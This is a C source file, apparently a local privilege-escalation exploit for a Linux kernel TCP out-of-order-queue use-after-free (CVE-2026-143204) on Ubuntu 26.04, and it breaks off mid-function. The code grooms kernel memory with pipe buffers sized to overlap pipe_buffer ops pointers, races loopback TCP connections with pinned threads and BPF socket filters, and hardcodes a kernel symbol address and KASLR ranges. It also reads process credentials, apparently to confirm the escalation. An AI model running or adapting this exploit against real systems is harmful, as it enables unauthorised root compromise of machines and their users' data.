/*
 * Use-After-Free (CVE-2026-143204): TCP request-child out-of-order-queue shallow-copy use-after-free
 *
 * Target: Ubuntu 26.04 (7.0.0-30-generic)
 *
 * Copyright (c) 2026 Hyunwoo Kim (@v4bel)
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <limits.h>
#include <linux/filter.h>
#ifndef SKF_AD_NLATTR
#define SKF_AD_NLATTR 12
#endif
#include <linux/sock_diag.h>
#include <linux/tcp.h>
#include <net/if.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/xattr.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <grp.h>
#include <sys/prctl.h>
#include <time.h>
#include <unistd.h>

#ifndef BPF_MAXINSNS
#define BPF_MAXINSNS 4096
#endif

#ifndef IP_MINTTL
#define IP_MINTTL 21
#endif

#ifndef TCP_ESTABLISHED
#define TCP_ESTABLISHED 1
#endif

#define CBPF_HOT_INSNS 4082U
#define CBPF_PAY_OFFSET_INSNS 2048U
#define LOST_LEN 96U
#define OOO_LEN 64U
#define PIPE_FILL_LEN 8193U
#define EXPECTED_PIPE_CAPACITY 65536
#define MAX_PIPE_COUNT 768U
#define FD_RESERVE 48U
#define GLOBAL_RUNTIME_SEC 240U
#define CONNECT_TIMEOUT_MS 500U
#define BARRIER_TIMEOUT_MS 2000U
#define RETRANSMIT_TIMEOUT_MS 15000U
#define RACE_DELAY_US 8U

struct pair {
	int tx;
	int rx;
};

struct pipe_buffer_layout {
	void *page;
	uint32_t offset;
	uint32_t len;
	const void *ops;
	uint32_t flags;
	unsigned long private_value;
};

_Static_assert(sizeof(void *) == 8, "this probe targets the x86-64 guest");
_Static_assert(sizeof(struct pipe_buffer_layout) == 40,
	       "unexpected x86-64 pipe_buffer size");
_Static_assert(2U * sizeof(struct pipe_buffer_layout) +
	       offsetof(struct pipe_buffer_layout, ops) == LOST_LEN,
	       "L length must align B with pipe_buffer[2].ops");

struct cred_snapshot {
	unsigned int uid[4];
	unsigned int gid[4];
	uint64_t cap_inh;
	uint64_t cap_prm;
	uint64_t cap_eff;
	uint64_t cap_bnd;
	uint64_t cap_amb;
	bool have_uid;
	bool have_gid;
	bool have_cap_inh;
	bool have_cap_prm;
	bool have_cap_eff;
	bool have_cap_bnd;
	bool have_cap_amb;
};

struct aux_sender_arg {
	struct pair *pair;
	int cpu;
};

static uint64_t global_deadline_ns;
static volatile sig_atomic_t interrupted;

static inline void cpu_relax_local(void)
{
#if defined(__x86_64__) || defined(__i386__)
	__asm__ __volatile__("pause" ::: "memory");
#else
	atomic_signal_fence(memory_order_seq_cst);
#endif
}

static uint64_t monotonic_ns(void)
{
	struct timespec now;

	if (clock_gettime(CLOCK_MONOTONIC, &now) != 0) {
		perror("clock_gettime");
		exit(EXIT_FAILURE);
	}
	return (uint64_t)now.tv_sec * UINT64_C(1000000000) +
	       (uint64_t)now.tv_nsec;
}

static uint64_t deadline_after_ms(unsigned int milliseconds)
{
	uint64_t local = monotonic_ns() +
		(uint64_t)milliseconds * UINT64_C(1000000);

	return local < global_deadline_ns ? local : global_deadline_ns;
}

static bool stopping(void)
{
	return interrupted != 0 || monotonic_ns() >= global_deadline_ns;
}

static void signal_handler(int signal_number)
{
	(void)signal_number;
	interrupted = 1;
}

static void install_signal_handlers(void)
{
	struct sigaction action;

	memset(&action, 0, sizeof(action));
	action.sa_handler = signal_handler;
	sigemptyset(&action.sa_mask);
	if (sigaction(SIGALRM, &action, NULL) != 0 ||
	    sigaction(SIGINT, &action, NULL) != 0 ||
	    sigaction(SIGTERM, &action, NULL) != 0) {
		perror("sigaction");
		exit(EXIT_FAILURE);
	}
	action.sa_handler = SIG_IGN;
	if (sigaction(SIGPIPE, &action, NULL) != 0) {
		perror("sigaction(SIGPIPE)");
		exit(EXIT_FAILURE);
	}
}

static int parse_status_hex(const char *line, const char *prefix,
			    uint64_t *value)
{
	const char *number;
	char *end = NULL;
	unsigned long long parsed;

	if (strncmp(line, prefix, strlen(prefix)) != 0)
		return 0;
	number = line + strlen(prefix);
	errno = 0;
	parsed = strtoull(number, &end, 16);
	if (errno != 0 || end == number)
		return -1;
	*value = (uint64_t)parsed;
	return 1;
}

static int read_credentials(struct cred_snapshot *credentials)
{
	FILE *status;
	char line[256];

	memset(credentials, 0, sizeof(*credentials));
	status = fopen("/proc/self/status", "re");
	if (status == NULL)
		return -1;
	while (fgets(line, sizeof(line), status) != NULL) {
		int parsed;

		if (sscanf(line, "Uid:%u%u%u%u", &credentials->uid[0],
			   &credentials->uid[1], &credentials->uid[2],
			   &credentials->uid[3]) == 4) {
			credentials->have_uid = true;
			continue;
		}
		if (sscanf(line, "Gid:%u%u%u%u", &credentials->gid[0],
			   &credentials->gid[1], &credentials->gid[2],
			   &credentials->gid[3]) == 4) {
			credentials->have_gid = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapInh:", &credentials->cap_inh);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_inh = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapPrm:", &credentials->cap_prm);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_prm = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapEff:", &credentials->cap_eff);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_eff = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapBnd:", &credentials->cap_bnd);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_bnd = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapAmb:", &credentials->cap_amb);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_amb = true;
		}
	}
	if (ferror(status) != 0)
		goto malformed;
	fclose(status);
	if (!credentials->have_uid || !credentials->have_gid ||
	    !credentials->have_cap_inh || !credentials->have_cap_prm ||
	    !credentials->have_cap_eff || !credentials->have_cap_bnd ||
	    !credentials->have_cap_amb) {
		errno = EPROTO;
		return -1;
	}
	return 0;

malformed:
	fclose(status);
	errno = EPROTO;
	return -1;
}

static bool credentials_are_safe(const struct cred_snapshot *credentials)
{
	const uint64_t full_bounding_set = UINT64_C(0x1ffffffffff);
	unsigned int i;

	(void)full_bounding_set;
	for (i = 0; i < 4; i++) {
		if (credentials->uid[i] == 0U || credentials->gid[i] == 0U)
			return false;
	}
	return credentials->cap_inh == 0 && credentials->cap_prm == 0 &&
	       credentials->cap_eff == 0 &&
	       credentials->cap_amb == 0;
}

static void dump_optmem_diag(void)
{
	FILE *f = fopen("/proc/sys/net/core/optmem_max", "re");
	char buf[64];

	if (f == NULL) {
		fprintf(stderr, "diag startup: optmem_max unreadable: %s\n",
			strerror(errno));
		return;
	}
	if (fgets(buf, sizeof(buf), f) != NULL)
		fprintf(stderr, "diag startup: optmem_max=%s", buf);
	fclose(f);
}

static void dump_status_diag(const char *tag)
{
	FILE *status = fopen("/proc/self/status", "re");
	char line[256];

	if (status == NULL) {
		fprintf(stderr, "diag %s: /proc/self/status open failed: %s\n",
			tag, strerror(errno));
		return;
	}
	while (fgets(line, sizeof(line), status) != NULL) {
		if (strncmp(line, "Uid:", 4) == 0 ||
		    strncmp(line, "Gid:", 4) == 0 ||
		    strncmp(line, "CapInh:", 7) == 0 ||
		    strncmp(line, "CapPrm:", 7) == 0 ||
		    strncmp(line, "CapEff:", 7) == 0 ||
		    strncmp(line, "CapBnd:", 7) == 0 ||
		    strncmp(line, "CapAmb:", 7) == 0 ||
		    strncmp(line, "Seccomp:", 8) == 0 ||
		    strncmp(line, "NoNewPrivs:", 11) == 0) {
			fprintf(stderr, "diag %s: %s", tag, line);
		}
	}
	fclose(status);
}

static int check_inherited_fds(void)
{
	bool standard_seen[3] = { false, false, false };
	unsigned int extra = 0U;
	struct dirent *entry;
	DIR *directory;
	int scan_fd;
	int saved = 0;

	directory = opendir("/proc/self/fd");
	if (directory == NULL)
		return errno;
	scan_fd = dirfd(directory);
	if (scan_fd < 0) {
		saved = errno != 0 ? errno : EIO;
		goto out;
	}
	errno = 0;
	while ((entry = readdir(directory)) != NULL) {
		char *end = NULL;
		long descriptor;

		if (entry->d_name[0] == '.')
			continue;
		errno = 0;
		descriptor = strtol(entry->d_name, &end, 10);
		if (errno != 0 || end == entry->d_name || *end != '\0' ||
		    descriptor < 0 || descriptor > INT_MAX) {
			saved = EPROTO;
			goto out;
		}
		if ((int)descriptor == scan_fd)
			continue;
		if (descriptor <= 2) {
			standard_seen[descriptor] = true;
			continue;
		}
		extra++;
	}
	if (errno != 0) {
		saved = errno;
		goto out;
	}
	if (!standard_seen[0] || !standard_seen[1] || !standard_seen[2])
		saved = EBADF;
out:
	if (closedir(directory) != 0 && saved == 0)
		saved = errno != 0 ? errno : EIO;
	return saved;
}

static int check_initial_namespaces(void)
{
	static const struct {
		const char *name;
		ino_t inode;
	} expected[] = {
		{ "user", (ino_t)4026531837U },
		{ "net", (ino_t)4026531833U },
	};
	struct stat self_namespace;
	char self_path[64];
	unsigned int i;

	for (i = 0; i < sizeof(expected) / sizeof(expected[0]); i++) {
		if (snprintf(self_path, sizeof(self_path), "/proc/self/ns/%s",
			     expected[i].name) >= (int)sizeof(self_path))
			return ENAMETOOLONG;
		if (stat(self_path, &self_namespace) != 0)
			return errno != 0 ? errno : EIO;
		if (self_namespace.st_ino != expected[i].inode)
			return EPERM;
	}
	return 0;
}

static int check_loopback_up(void)
{
	struct if_nameindex *interfaces;
	struct if_nameindex *entry;
	struct ifreq request;
	unsigned int interface_count = 0;
	bool found_loopback = false;
	int descriptor;
	int saved;

	interfaces = if_nameindex();
	if (interfaces == NULL)
		return errno != 0 ? errno : EIO;
	for (entry = interfaces; entry->if_index != 0 && entry->if_name != NULL;
	     entry++) {
		interface_count++;
		if (strcmp(entry->if_name, "lo") == 0)
			found_loopback = true;
	}
	if_freenameindex(interfaces);
	(void)interface_count;
	if (!found_loopback)
		return ENETUNREACH;

	descriptor = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
	if (descriptor < 0)
		return errno;
	memset(&request, 0, sizeof(request));
	(void)snprintf(request.ifr_name, sizeof(request.ifr_name), "lo");
	if (ioctl(descriptor, SIOCGIFFLAGS, &request) != 0) {
		saved = errno;
		close(descriptor);
		return saved;
	}
	close(descriptor);
	if ((request.ifr_flags & IFF_LOOPBACK) == 0 ||
	    (request.ifr_flags & IFF_UP) == 0)
		return ENETDOWN;
	return 0;
}

static int pin_current_thread(int cpu)
{
	cpu_set_t set;

	if (cpu < 0)
		return EINVAL;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof(set), &set) != 0)
		return errno;
	return 0;
}

static struct sock_filter filter_instruction(uint16_t code, uint8_t jt,
					      uint8_t jf, uint32_t k)
{
	struct sock_filter instruction;

	instruction.code = code;
	instruction.jt = jt;
	instruction.jf = jf;
	instruction.k = k;
	return instruction;
}

static unsigned int hot_filter_length;

static int attach_hot_filter(int descriptor,
			     const struct sock_filter *filter)
{
	struct sock_fprog program = {
		.len = (unsigned short)hot_filter_length,
		.filter = (struct sock_filter *)(uintptr_t)filter,
	};

	if (setsockopt(descriptor, SOL_SOCKET, SO_ATTACH_FILTER, &program,
		       sizeof(program)) != 0)
		return errno;
	return 0;
}

static int detach_filter(int descriptor)
{
	int zero = 0;

	if (setsockopt(descriptor, SOL_SOCKET, SO_DETACH_FILTER, &zero,
		       sizeof(zero)) != 0)
		return errno;
	return 0;
}

static int set_integer_option(int descriptor, int level, int option,
			      int value)
{
	if (setsockopt(descriptor, level, option, &value, sizeof(value)) != 0)
		return errno;
	return 0;
}

static int connect_until(int descriptor, const struct sockaddr *address,
			 socklen_t address_length, uint64_t deadline_ns)
{
	unsigned int attempts = 0;

	for (;;) {
		int result = connect(descriptor, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (++attempts >= 128U)
			break;
		cpu_relax_local();
	}
	for (;;) {
		struct pollfd poll_descriptor = {
			.fd = descriptor,
			.events = POLLOUT,
		};
		uint64_t now = monotonic_ns();
		int timeout;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		timeout = (int)((deadline_ns - now + UINT64_C(999999)) /
				UINT64_C(1000000));
		if (timeout < 1)
			timeout = 1;
		result = poll(&poll_descriptor, 1, timeout);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(descriptor, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static int accept_until(int listener, uint64_t deadline_ns)
{
	unsigned int attempts = 0;

	for (;;) {
		int descriptor = accept4(listener, NULL, NULL,
					 SOCK_NONBLOCK | SOCK_CLOEXEC);

		if (descriptor >= 0)
			return descriptor;
		if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
			return -errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return -ETIMEDOUT;
		if (++attempts >= 128U)
			break;
		cpu_relax_local();
	}
	for (;;) {
		struct pollfd descriptor = { .fd = listener, .events = POLLIN };
		uint64_t now = monotonic_ns();
		int timeout;
		int result;
		int accepted;

		if (interrupted != 0 || now >= deadline_ns)
			return -ETIMEDOUT;
		timeout = (int)((deadline_ns - now + UINT64_C(999999)) /
				UINT64_C(1000000));
		if (timeout < 1)
			timeout = 1;
		result = poll(&descriptor, 1, timeout);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return -errno;
		}
		if (result == 0)
			return -ETIMEDOUT;
		accepted = accept4(listener, NULL, NULL,
				   SOCK_NONBLOCK | SOCK_CLOEXEC);
		if (accepted >= 0)
			return accepted;
		if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
			return -errno;
	}
}

static int make_listener(const struct sock_filter *filter, bool deferred,
			 struct sockaddr_in *bound_address)
{
	struct sockaddr_in address;
	socklen_t address_length = sizeof(*bound_address);
	int descriptor;
	int error_number;
	int one = 1;

	descriptor = socket(AF_INET,
			    SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (descriptor < 0) {
		error_number = errno;
		fprintf(stderr, "diag make_listener: socket errno=%d (%s)\n",
			error_number, strerror(error_number));
		return -error_number;
	}
	if (setsockopt(descriptor, SOL_SOCKET, SO_REUSEADDR, &one,
		       sizeof(one)) != 0) {
		error_number = errno;
		fprintf(stderr, "diag make_listener: SO_REUSEADDR errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	if (setsockopt(descriptor, IPPROTO_TCP, TCP_NODELAY, &one,
		       sizeof(one)) != 0) {
		error_number = errno;
		fprintf(stderr, "diag make_listener: TCP_NODELAY errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	if (deferred &&
	    setsockopt(descriptor, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one,
		       sizeof(one)) != 0) {
		error_number = errno;
		fprintf(stderr, "diag make_listener: TCP_DEFER_ACCEPT errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin_family = AF_INET;
	address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	if (bind(descriptor, (struct sockaddr *)&address, sizeof(address)) != 0) {
		error_number = errno;
		fprintf(stderr, "diag make_listener: bind errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	if (listen(descriptor, 64) != 0) {
		error_number = errno;
		fprintf(stderr, "diag make_listener: listen errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	if (filter != NULL) {
		error_number = attach_hot_filter(descriptor, filter);
		if (error_number != 0) {
			fprintf(stderr, "diag make_listener: SO_ATTACH_FILTER(len=%u) errno=%d (%s)\n",
				hot_filter_length, error_number, strerror(error_number));
			goto failure;
		}
	}
	if (getsockname(descriptor, (struct sockaddr *)bound_address,
			&address_length) != 0) {
		error_number = errno;
		fprintf(stderr, "diag make_listener: getsockname errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	return descriptor;

failure:
	close(descriptor);
	return -error_number;
}

static int make_aux_pair(const struct sock_filter *filter, struct pair *pair)
{
	struct sockaddr_in address;
	int listener;
	int error_number;
	int accepted;

	pair->tx = -1;
	pair->rx = -1;
	listener = make_listener(NULL, false, &address);
	if (listener < 0) {
		fprintf(stderr, "diag make_aux_pair: make_listener errno=%d (%s)\n",
			-listener, strerror(-listener));
		return -listener;
	}
	pair->tx = socket(AF_INET,
			  SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (pair->tx < 0) {
		error_number = errno;
		fprintf(stderr, "diag make_aux_pair: tx socket errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	error_number = set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0) {
		fprintf(stderr, "diag make_aux_pair: tx TCP_NODELAY errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	error_number = connect_until(pair->tx, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0) {
		fprintf(stderr, "diag make_aux_pair: connect errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	accepted = accept_until(listener, deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (accepted < 0) {
		error_number = -accepted;
		fprintf(stderr, "diag make_aux_pair: accept errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	pair->rx = accepted;
	error_number = set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0) {
		fprintf(stderr, "diag make_aux_pair: rx TCP_NODELAY errno=%d (%s)\n",
			error_number, strerror(error_number));
		goto failure;
	}
	error_number = attach_hot_filter(pair->rx, filter);
	if (error_number != 0) {
		fprintf(stderr, "diag make_aux_pair: rx SO_ATTACH_FILTER(len=%u) errno=%d (%s)\n",
			hot_filter_length, error_number, strerror(error_number));
		goto failure;
	}
	close(listener);
	fprintf(stderr, "diag make_aux_pair: OK\n");
	return 0;

failure:
	if (pair->rx >= 0)
		close(pair->rx);
	if (pair->tx >= 0)
		close(pair->tx);
	close(listener);
	pair->rx = -1;
	pair->tx = -1;
	return error_number;
}

static int send_once(int descriptor, const void *data, size_t length)
{
	ssize_t sent;

	do {
		sent = send(descriptor, data, length, MSG_DONTWAIT | MSG_NOSIGNAL);
	} while (sent < 0 && errno == EINTR && !stopping());
	if (sent == (ssize_t)length)
		return 0;
	return sent < 0 ? errno : EIO;
}

static void busy_wait_us(unsigned int microseconds)
{
	uint64_t end = monotonic_ns() +
		(uint64_t)microseconds * UINT64_C(1000);

	if (end > global_deadline_ns)
		end = global_deadline_ns;
	while (interrupted == 0 && monotonic_ns() < end)
		cpu_relax_local();
}

static int read_ooo_packets(int descriptor, unsigned int *packets)
{
	uint32_t information[SK_MEMINFO_VARS];
	socklen_t size = sizeof(information);

	memset(information, 0, sizeof(information));
	if (getsockopt(descriptor, SOL_SOCKET, SO_MEMINFO, information,
		       &size) != 0)
		return errno;
	/* 4.19 has no tcpi_rcv_ooopack; use sk_rmem_alloc as the gate. */
	*packets = information[SK_MEMINFO_RMEM_ALLOC];
	return 0;
}

static int read_socket_meminfo(int descriptor, unsigned int *rmem_bytes,
			       unsigned int *backlog_bytes)
{
	uint32_t information[SK_MEMINFO_VARS];
	socklen_t size = sizeof(information);

	memset(information, 0, sizeof(information));
	if (getsockopt(descriptor, SOL_SOCKET, SO_MEMINFO, information,
		       &size) != 0)
		return errno;
	if (size < (SK_MEMINFO_BACKLOG + 1U) * sizeof(information[0]))
		return EPROTO;
	*rmem_bytes = information[SK_MEMINFO_RMEM_ALLOC];
	*backlog_bytes = information[SK_MEMINFO_BACKLOG];
	return 0;
}

static int wait_for_queued_bytes(int descriptor, int required,
				 uint64_t deadline_ns, int *last_value)
{
	for (;;) {
		int queued = 0;

		if (ioctl(descriptor, FIONREAD, &queued) != 0)
			return errno;
		*last_value = queued;
		if (queued >= required)
			return 0;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		usleep(1000);
	}
}

static int consume_exact(int descriptor, size_t length)
{
	unsigned char buffer[LOST_LEN];
	size_t offset = 0;

	if (length > sizeof(buffer))
		return EINVAL;
	while (offset < length) {
		ssize_t received = recv(descriptor, buffer + offset,
					length - offset, MSG_DONTWAIT);

		if (received > 0) {
			offset += (size_t)received;
			continue;
		}
		if (received < 0 && errno == EINTR)
			continue;
		return received < 0 ? errno : ECONNRESET;
	}
	return 0;
}

static int wait_for_all_acked(int descriptor, uint64_t deadline_ns,
			      unsigned int *last_unacked)
{
	for (;;) {
		struct tcp_info information;
		socklen_t size = sizeof(information);

		memset(&information, 0, sizeof(information));
		if (getsockopt(descriptor, IPPROTO_TCP, TCP_INFO, &information,
			       &size) != 0)
			return errno;
		*last_unacked = information.tcpi_unacked;
		if (information.tcpi_unacked == 0)
			return 0;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		usleep(1000);
	}
}

static unsigned int pipe_budget_from_rlimit(void)
{
	struct rlimit limit;
	uint64_t descriptors;

	if (getrlimit(RLIMIT_NOFILE, &limit) != 0)
		return 0;
	if (limit.rlim_cur < limit.rlim_max) {
		limit.rlim_cur = limit.rlim_max;
		if (setrlimit(RLIMIT_NOFILE, &limit) != 0)
			return 0;
	}
	descriptors = limit.rlim_cur == RLIM_INFINITY ?
		UINT64_C(1000000) : (uint64_t)limit.rlim_cur;
	if (descriptors <= FD_RESERVE)
		return 0;
	descriptors = (descriptors - FD_RESERVE) / 2U;
	if (descriptors > MAX_PIPE_COUNT)
		descriptors = MAX_PIPE_COUNT;
	return (unsigned int)descriptors;
}

static unsigned int create_pipes(int (*pipes)[2], unsigned int requested)
{
	unsigned int made = 0;

	while (made < requested && !stopping()) {
		int capacity;

		if (pipe2(pipes[made], O_CLOEXEC) != 0)
			break;
		capacity = fcntl(pipes[made][1], F_GETPIPE_SZ);
		if (capacity != EXPECTED_PIPE_CAPACITY) {
			close(pipes[made][0]);
			close(pipes[made][1]);
			break;
		}
		made++;
	}
	return made;
}

static unsigned int fill_pipes(int (*pipes)[2], unsigned int made)
{
	static unsigned char data[PIPE_FILL_LEN];
	unsigned int filled = 0;
	unsigned int i;

	memset(data, 'Q', sizeof(data));
	for (i = 0; i < made && !stopping(); i++) {
		size_t offset = 0;

		while (offset < sizeof(data)) {
			ssize_t written = write(pipes[i][1], data + offset,
						sizeof(data) - offset);

			if (written > 0) {
				offset += (size_t)written;
				continue;
			}
			if (written < 0 && errno == EINTR && !stopping())
				continue;
			break;
		}
		if (offset != sizeof(data))
			break;
		filled++;
	}
	return filled;
}

#include <linux/futex.h>
#include <sys/syscall.h>
#define DISTINCT_MAX_ATTEMPTS 32U
#define DISTINCT_DEFAULT_ATTEMPTS 8U
#define DISTINCT_DEFAULT_DELAY_US 100U
#define DISTINCT_DEFAULT_LEAD_NS 10000U
#define DISTINCT_DEFAULT_Q_LAG_NS 0U
#define DISTINCT_DEFAULT_V_LAG_NS 0U
#define DISTINCT_FILTER_EPROG_TARGET 2500U
#define DISTINCT_BASE_PORT 20000U
#define DISTINCT_PORT_GAP 4096U
#define DISTINCT_FULL_PORT_SLOTS 34U
#define DISTINCT_FAST_CONNECTS 128U
#define DISTINCT_RETAIN_TIMEOUT_MS 65000
#define DISTINCT_MAX_X_DIVS 134U
#define DISTINCT_DEFAULT_X_DIVS 0U
#define DISTINCT_HOT_ATTR_COUNT 350U
#define DISTINCT_OLD_PAYLOAD_LEN (1U + 4U * DISTINCT_HOT_ATTR_COUNT)
#define DISTINCT_ANON_PIPE_BUF_OPS UINT64_C(0xffffff80097e8a80)
#define DISTINCT_KASLR_ALIGN UINT64_C(0x200000)
#define DISTINCT_KASLR_MAX UINT64_C(0x3000000000)

_Static_assert(DISTINCT_BASE_PORT > 1024U,
	       "fixed race ports must be unprivileged");
_Static_assert(DISTINCT_BASE_PORT + DISTINCT_PORT_GAP +
	       (DISTINCT_FULL_PORT_SLOTS * 32U) + DISTINCT_MAX_ATTEMPTS <
	       32768U,
	       "all full-chain race ports must stay below ephemeral range");

struct distinct_config {
	unsigned int attempts;
	unsigned int delay_us;
	unsigned int lead_ns;
	unsigned int lead_step_ns;
	unsigned int delay_step_us;
	unsigned int q_lag_ns;
	unsigned int v_lag_ns;
	unsigned int x_divs;
	unsigned int port_offset;
};

struct distinct_old_arg {
	atomic_int ready;
	atomic_int go;
	atomic_int cancel;
	atomic_int armed;
	atomic_int done;
	atomic_int error;
	uint16_t port;
	int cpu;
	int fd;
	uint64_t armed_ns;
	uint64_t armed_cpu_ns;
	uint64_t send_return_ns;
};

struct distinct_dual_lane {
	atomic_int ready;
	atomic_int go;
	atomic_int cancel;
	atomic_int done;
	struct sockaddr_in6 destination;
	struct distinct_old_arg *old;
	uint64_t start_ns;
	uint64_t deadline_ns;
	int fd;
	int accepted_fd;
	int cpu;
	bool sender;
	bool listener;
	bool l_done;
	bool v_done;
	bool l_before_v;
	bool peer_inflight_at_v;
	bool peer_inflight_sampled;
	int first_connect_errno;
	int final_error;
	ssize_t early_l;
	ssize_t early_v;
	ssize_t late_l;
	ssize_t late_v;
	uint64_t connect_start_ns;
	uint64_t connect_return_ns;
	uint64_t connected_ns;
	uint64_t accept_ns;
	uint64_t establish_ns;
	uint64_t l_send_ns;
	uint64_t v_send_ns;
};

struct distinct_aux_arg {
	struct pair *pair;
	atomic_int ready;
	atomic_int phase;
	atomic_int b_done;
	atomic_int release;
	atomic_int error;
	int cpu;
};

struct distinct_race_result {
	int victim_fd;
	int q_fd;
	int old_fd;
	unsigned int attempt;
	unsigned int victim_ooo;
	struct {
		int victim_fd;
		int q_fd;
		int old_fd;
	} held[DISTINCT_MAX_ATTEMPTS];
	unsigned int held_count;
	unsigned int used_delay_us;
	unsigned int used_lead_ns;
	bool hazardous;
	bool quarantine_required;
};

static _Noreturn void distinct_quarantine(const char *reason, bool success);

static int distinct_futex_wait(atomic_int *word, int expected)
{
	struct timespec timeout = { .tv_sec = 0, .tv_nsec = 10000000 };
	int *address = (int *)(void *)word;

	if (syscall(SYS_futex, address, FUTEX_WAIT_PRIVATE, expected, &timeout,
		    NULL, 0) == 0)
		return 0;
	if (errno == EAGAIN || errno == EINTR || errno == ETIMEDOUT)
		return 0;
	return errno;
}

static void distinct_futex_wake(atomic_int *word)
{
	int *address = (int *)(void *)word;

	(void)syscall(SYS_futex, address, FUTEX_WAKE_PRIVATE, INT_MAX, NULL,
		      NULL, 0);
}

static bool distinct_wait_nonzero(atomic_int *word, uint64_t deadline_ns)
{
	while (atomic_load_explicit(word, memory_order_acquire) == 0) {
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

static long distinct_cpu_freq_khz(int cpu)
{
	char path[128];
	FILE *file;
	long value = -1;

	snprintf(path, sizeof(path),
		 "/sys/devices/system/cpu/cpu%d/cpufreq/cpuinfo_max_freq", cpu);
	file = fopen(path, "r");
	if (file == NULL) {
		snprintf(path, sizeof(path),
			 "/sys/devices/system/cpu/cpu%d/cpufreq/scaling_max_freq",
			 cpu);
		file = fopen(path, "r");
	}
	if (file == NULL)
		return -1;
	if (fscanf(file, "%ld", &value) != 1)
		value = -1;
	fclose(file);
	return value;
}

static void distinct_choose_cpus(int *old_cpu, int *morph_cpu,
				 int *v_cpu, int *q_cpu,
				 unsigned int *count)
{
	cpu_set_t allowed;
	struct {
		int cpu;
		long freq;
	} list[CPU_SETSIZE];
	int n = 0;
	int i, j;
	int old_index = -1;

	*old_cpu = -1;
	*morph_cpu = -1;
	*v_cpu = -1;
	*q_cpu = -1;
	*count = 0;
	CPU_ZERO(&allowed);
	if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0)
		return;
	for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
		if (!CPU_ISSET(cpu, &allowed))
			continue;
		if (n >= CPU_SETSIZE)
			break;
		list[n].cpu = cpu;
		list[n].freq = distinct_cpu_freq_khz(cpu);
		n++;
	}
	*count = (unsigned int)n;
	for (i = 0; i < n; i++) {
		for (j = i + 1; j < n; j++) {
			bool swap = false;

			if (list[j].freq > list[i].freq)
				swap = true;
			else if (list[j].freq == list[i].freq &&
				 list[j].cpu > list[i].cpu)
				swap = true;
			if (swap) {
				int tcpu = list[i].cpu;
				long tfreq = list[i].freq;

				list[i].cpu = list[j].cpu;
				list[i].freq = list[j].freq;
				list[j].cpu = tcpu;
				list[j].freq = tfreq;
			}
		}
	}
	if (n >= 4) {
		for (old_index = n - 1; old_index >= 3; old_index--) {
			if (list[old_index].freq != list[3].freq)
				break;
		}
		if (old_index < 3)
			old_index = 3;
		*old_cpu = list[old_index].cpu;
		*morph_cpu = list[0].cpu;
		*v_cpu = list[1].cpu;
		*q_cpu = list[2].cpu;
	}
}

static struct sock_filter *distinct_build_hot_filter(unsigned int x_divs)
{
	struct sock_filter *program = NULL;
